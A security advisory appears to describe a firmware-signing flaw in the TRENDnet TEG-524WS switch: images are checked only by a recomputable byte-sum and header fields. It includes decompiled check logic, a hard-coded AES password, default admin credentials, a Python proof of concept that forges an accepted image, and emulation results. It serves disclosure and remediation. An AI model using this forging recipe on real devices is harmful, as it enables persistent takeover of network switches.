# TRENDnet TEG-524WS — Firmware update accepts forged images: no signature, only a 32-bit byte-sum and three header fields

| Field | Value |
|---|---|
| CVE ID | Pending (reserved) |
| CWE | CWE-494 (Download of Code Without Integrity Check); CWE-345 (Insufficient Verification of Data Authenticity) |
| CVSS 3.1 | 7.2 `CVSS:3.1/AV:N/AC:L/PR:H/UI:N/S:U/C:H/I:H/A:H` |
| Affected firmware | `TEG-524WS_FW_3-01-012.zip` (V3.01.012, 2021; also contains V1.10.026 and V2.10.024) |
| SHA-256 | `853be9ca9b1dff90439368608c7f60490e2e7f9b4021ebd9dd2d14d37c8129f1` |
| Vendor | TRENDnet (Alpha Networks "CYPRESS/ISS" software, `/usr/bin/ISS.exe`, MIPS32 big-endian, uClibc 0.9.28) |
| Firmware ID | B16-27 |
| Report date | 2026-12-29 |

## CVE Submission Summary

The TRENDnet TEG-524WS firmware update mechanism authenticates images only with a recomputable 32-bit byte-sum and non-cryptographic header fields, with no digital signature check. Unmodified vendor verification code executed under QEMU accepted both a from-scratch forged plaintext image and a modified official image, and passed them to the flash writer.

- **Affected Product & Firmware:** TRENDnet TEG-524WS; `TEG-524WS_FW_3-01-012.zip` (V3.01.012, also containing V1.10.026 and V2.10.024).
- **Vulnerability Type & CWE:** CWE-494 (Download of Code Without Integrity Check); CWE-345 (Insufficient Verification of Data Authenticity); CVSS 3.1: 7.2 (`CVSS:3.1/AV:N/AC:L/PR:H/UI:N/S:U/C:H/I:H/A:H`).
- **Vulnerable Component / Function:** `/usr/bin/ISS.exe` — `CmFirmwareWriteFile()` (0x19c611c), `CmFirmwareVerifyChecksum()` (0x19c4b20), and `CmFirmwareCheckHeader()` (0x19c3254).
- **Attack Vector & Preconditions:** Delivery of a crafted firmware image through an upgrade entry point (web upload, CLI/TFTP, device TFTP server, or SNMP) using administrative access (`PR:H`), or the factory-default `admin`/`admin` credentials.
- **Confirmed Impact:** Persistent arbitrary firmware execution as root, full switch compromise, and rollback to older official firmware such as V1.10.026.

## Summary

The firmware update path of the TRENDnet TEG-524WS Web Smart switch never verifies a digital signature.
Every upgrade entry point (web upload, CLI/TFTP, device-side TFTP server, SNMP `cmfw` objects) converges on
`CmFirmwareWriteFile()` in `/usr/bin/ISS.exe`. Its only integrity check is a 32-bit sum of the payload bytes
stored in the image header; the remaining checks compare a product string, a one-byte type value and a
board-version bitmask. Anyone who can use an upgrade entry point — the administrator account, which is
`admin`/`admin` on factory-default units — can therefore flash an attacker-built image, and older official
images are accepted as well (downgrade). The gate was re-verified statically and executed unmodified under
QEMU (full system and qemu-user): a forged image is accepted and handed to the flash writer.

## Vulnerability Details

All addresses are in `/usr/bin/ISS.exe` of the V2.10.024 rootfs (sha256
`c223b5837b76bf1861596e092c96a34739c99f2fddb6c9b4afa813d5e71df224`; file offset = address − 0x400000).
A `.hex` release is a chain of chunks, each a 0x40-byte header followed by `size` payload bytes:

| Offset | Size | Meaning |
|---|---|---|
| 0x00 | 4 | checksum = sum of all payload bytes modulo 2^32 (the only integrity value) |
| 0x04 | 16 | product / model name (`TRENDNET` in 2.10.024 and 3.01.012, `TEG-524WS` in 1.10.026) |
| 0x14 | 4 | constant 2 (not checked) |
| 0x18 | 16 | partition name: `boot`, `os` or `squashfs` (`strcmp`, 0x19c3098) |
| 0x28 | 1 | section id (not checked) |
| 0x29 | 1 | header size, 0x40 (also the first checksummed byte) |
| 0x2A | 1 | 1 = AES Crypt container (3.x images), 0 = plaintext |
| 0x2B | 1 | type value, must be 0 or 2 — its failure text is "Customer signature error!" |
| 0x2C | 4 | board-version bitmask (official images: 4) |
| 0x30 | 4 | payload size |
| 0x34 | 12 | ASCII load address |

Behaviour of the unmodified vendor code:

```c
CmFirmwareWriteFile(buf)                          /* 0x19c611c */
    OsixTskDelay(500);
    if (CmFirmwareVerifyChecksum(buf) != 1) { CmSysLogMsg(...); return -1; }        /* 0x19c6150-0x19c617c */
    CmSetFwStatus(3); OsixTskDelay(500);
    return CmFirmwareWriteDataToFlash(buf);        /* erase/write /dev/mtdchar{6,8,10,12} */  /* 0x19c61b0 */

CmFirmwareVerifyChecksum(buf)                     /* 0x19c4b20 */
    for (p = buf; name in {boot,os,squashfs}; p += p[0x29] + *(u32*)(p+0x30)) {
        sum = 0; for (i = 0; i < size; i++) sum += p[p[0x29] + i];                   /* 0x19c4bc4-0x19c4bd4 */
        if (sum != *(u32*)p)  -> "Image checksum fail !"                            /* 0x19c4bd8 */
        if (p[0x2A] == 1) CmFWImgDecryptHandler(p + p[0x29], &size);                 /* 0x19c4cc8 */
        if (CmFirmwareCheckHeader(p) != 1) -> "Illegal file causes firmware upgrade failure."
    }  return 1;

CmFirmwareCheckHeader(hdr)                        /* 0x19c3254 */
    if (!strncmp(hdr+4, "TRENDNET", 8)) { if (model == "TPE-1620WSF" && !floor(hdr,"2.10.014")) fail; }
    else if (strncmp(hdr+4, model, strlen(model)) || !floor(hdr,"1.10")) fail;  /* "series name and model name error!" */
    if (hdr[0x2B] != 0 && hdr[0x2B] != 2)    -> "Customer signature error!"          /* 0x19c3338 */
    board = nvram_get_board_version() ? value : 4;                                   /* 0x19c3360-0x19c3374 */
    if ((*(u32*)(hdr+0x2C) & board) == 0)    -> "Image is not for this board version!"
    return 1;
```

`floor()` (0x19c3144) is the only version-related test: it compares the version string in the 32-byte trailer
at the end of each payload with `"2.10.014"` / `"1.10"` and applies only to the two cases shown. Images
labelled `TRENDNET` — the official 2.10.024/3.01.012 releases and anything an attacker labels that way — are
never compared against the running version. No RSA/ECDSA or other signature check exists anywhere in the
chain; 3.x images only add AES-256-CBC + HMAC-SHA256 (embedded aescrypt 3.13, `decrypt_stream`) keyed by the
hard-coded ASCII password `65c59757231387f3e37f587f09464619` (0x1d6b3c8, copied at 0x19c49e0 and passed with
length 0x20 at 0x19c4a74) — and plaintext (`0x2A = 0`) chunks are accepted by the same code.

The byte-sum starts at `hdr[0x29]` (the header-size byte, `0x40` in official releases), so that attacker-controlled
byte only shifts which bytes are summed. For model-labelled images, the version floor is `>= 1.10` (requiring
exact equality with `1.10` only when `gu1FwUpgradeImageId == 1`); `TRENDNET`-labelled images on a TEG-524WS
bypass it entirely. An
empty board-profile model name also makes the product comparison vacuous (`strncmp(..., strlen("")) == 0`), and
a failed NVRAM read falls back to board version 4 — the mask of every official image. All upgrade entry points
converge on `CmFirmwareWriteFile` (referenced through four GOT slots). Factory-default credentials are
`admin`/`admin` (`gpi1FpamDefaultRootUser` / `gpi1FpamDefaultRootUserPasswd` → `"admin"`, 0x1dccba4/0x1dccba8).

![image](image/1.png)

![image](image/2.png)

## Proof of Concept

1. Split a release and confirm the header value is the plain byte-sum: `python3 poc/unpack_check.py <zip> <dir>`
   (all 7 chunks of the three releases: `hdr.sum == calc.sum`).
2. Forge an image with the vendor's header fields and attacker payload (`poc/make_images.py`, `build_chunk()`):

   ```python
   text     = (b"ATTACKER CONTROLLED FIRMWARE PAYLOAD - B16-27 PoC - "
               b"no signature, no vendor tooling, only the byte-sum was recomputed. ")
   payload  = (text * 64)[:0x1000 - 0x20] + b"9.99.999".ljust(0x10, b"\0") \
              + b"CAMEOTAG" + b"\0\0\0\1" + b"\xca\xfe\xba\xbe"
   chunk    = struct.pack(">I16sI16sBBBBII12s", sum(payload) & 0xFFFFFFFF, b"TRENDNET", 2,
                          b"squashfs", 4, 0x40, 0, 2, 4, len(payload), b"") + payload
   ```

3. Run it through the vendor gate: `bash poc/reproduce.sh <TEG-524WS_FW_3-01-012.zip> <scratch>`.

Expected: `T2b_forged_min.hex` → `[vendor trace] MSR: "Checksum ok!"`, `CmFirmwareWriteDataToFlash reached=1`,
`[verdict] ACCEPTED`. The forged chunk is 4160 bytes and contains no vendor code, key or tooling output.

## Impact

An attacker with access to an upgrade entry point flashes persistent firmware of their own choosing: `/etc/rc`
starts `ISS.exe` as root, so the attacker's code runs with full control of the switch and persists across
reboots (configuration, VLANs, forwarding of traffic on every port). The same path accepts the older official
1.10.026 release, so fixes can be rolled back. On units still using the documented default password this
requires no credential at all; otherwise it needs the single administrative account (CVSS `PR:H`). The 3.x
AES key is derived from a password stored in the binary, so the encryption is confidentiality only and should
be assumed to give no protection against forged images either; plaintext chunks bypass encryption altogether.

## Suggested Remediation

1. Verify an asymmetric signature (e.g. ECDSA/RSA over a hash of the whole image) with a public key stored in
   the device before any flash erase; remove the "Customer signature error!" path's reliance on a type byte.
2. Replace the byte-sum with a cryptographic digest and stop deriving the 3.x encryption key from a string in
   the binary; encryption is not authentication.
3. Add an anti-rollback counter (refuse images older than the running version) and force a password change at
   first login.

## Emulation Verification

**Level 1 — full-system QEMU.** `qemu-system-mips -M malta -cpu 24Kf -m 256 -kernel
~/datasets/kernels/mipseb/vmlinux-4.19.0-21-4kc-malta -initrd initrd.cpio.gz -append 'console=ttyS0,115200
rdinit=/init' -nic none` (`poc/emu/run_l1.sh`). The vendor 2.10.024 rootfs is the initramfs and the vendor
chain `/init` (BusyBox 1.00) → `/etc/inittab` (`::sysinit:/etc/rc`) → `/etc/rc` → `./ISS.exe` starts the
program under test, using a Linux 4.19 Malta kernel to boot the vendor userland.

**Level 2 — qemu-user.** `qemu-mips -L / /ISS.exe <image>` inside bubblewrap (`--unshare-user --unshare-pid
--unshare-net --unshare-ipc --unshare-uts`, read-only root, no `/proc`, no MTD) — `poc/emu/run_l2.sh`.

Both levels use the same harness (`poc/emu/patch_iss.py`, `driver.c`) to invoke the vendor update gate
directly. **Harness setup on a scratch copy of `ISS.exe`:** the ELF entry is replaced by a small driver
(8,792 bytes over unused json-c code at 0x7a7220) that loads an image and tail-calls `CmFirmwareWriteFile(buf)`;
ten GOT slots point to recording stubs instead of `OsixTskDelay`, `CmSetFwStatus`, `CmSysLogMsg`, `UtlTrcLog`,
`CmCdpApiTrapMsgNotify`, `CmFirmwareUpgradeSnmpTrap`, `CmAPIMockFun`, `CmAPISetFwSizeWithLock`,
`nvram_get_board_version` and `CmFirmwareWriteDataToFlash` (recording the flash-write call without erasing
flash). Device-state inputs are a board profile with model name `TEG-524WS`, NVRAM unavailable (exercising the
vendor fallback to board version 4), and an allocated `gFwOperateInfo`. The gate functions
(`CmFirmwareWriteFile`, `CmFirmwareVerifyChecksum`, `CmFirmwareCheckHeader`, `CmFWImgDecryptHandler`) are
byte-identical to the vendor binary (asserted by `patch_iss.py`). Both levels produced identical results:

| Case | Image handed to `CmFirmwareWriteFile()` | Observed result |
|---|---|---|
| T1 | official 2.10.024, untouched | ACCEPTED — "Checksum ok!", flash writer reached |
| T2 | official 2.10.024 with 1 KiB of attacker data inside the squashfs payload and version trailer `9.99.999`, byte-sum recomputed | **ACCEPTED**, flash writer reached |
| T2b | forged from scratch: 4 KiB `squashfs` chunk of attacker text, product `TRENDNET` | **ACCEPTED**, flash writer reached |
| T3 | T2b with one payload byte flipped after the sum | REJECTED — "Image checksum fail !" |
| T4 | T2b with type byte `0x2B = 1` | REJECTED — "Customer signature error!" |
| T5 | T2b with product `NOVENDOR-XX` | REJECTED — "series name and model name error!" |
| T5b | T5, board profile without a model name | ACCEPTED (`strncmp(..., strlen(""))` is vacuous) |
| T6 | T2b with board mask 8 | REJECTED — "Image is not for this board version!" |
| T7 | official 1.10.026 (older release) | ACCEPTED, flash writer reached (downgrade) |
| T7c | T7 with `gu1FwUpgradeImageId = 0` | REJECTED — "series name and model name error!" (floor `1.10`) |
| T8 | official 3.01.012 (AES Crypt chunks) | decrypted in place (`41 45 53 02` → `73 71 73 68`), ACCEPTED |

![image](image/3_emulation.png)

![image](image/4_emulation.png)

![image](image/5_emulation.png)

## References

- Firmware URL: https://downloads.trendnet.com/TEG-524WS/firmware/TEG-524WS_FW_3-01-012.zip
- Firmware ID: B16-27 — recorded execution artifacts: `emulation_evidence/`
- PoC, harness scripts, and raw logs: `poc/` (`README.md`, `emu/logs/`)
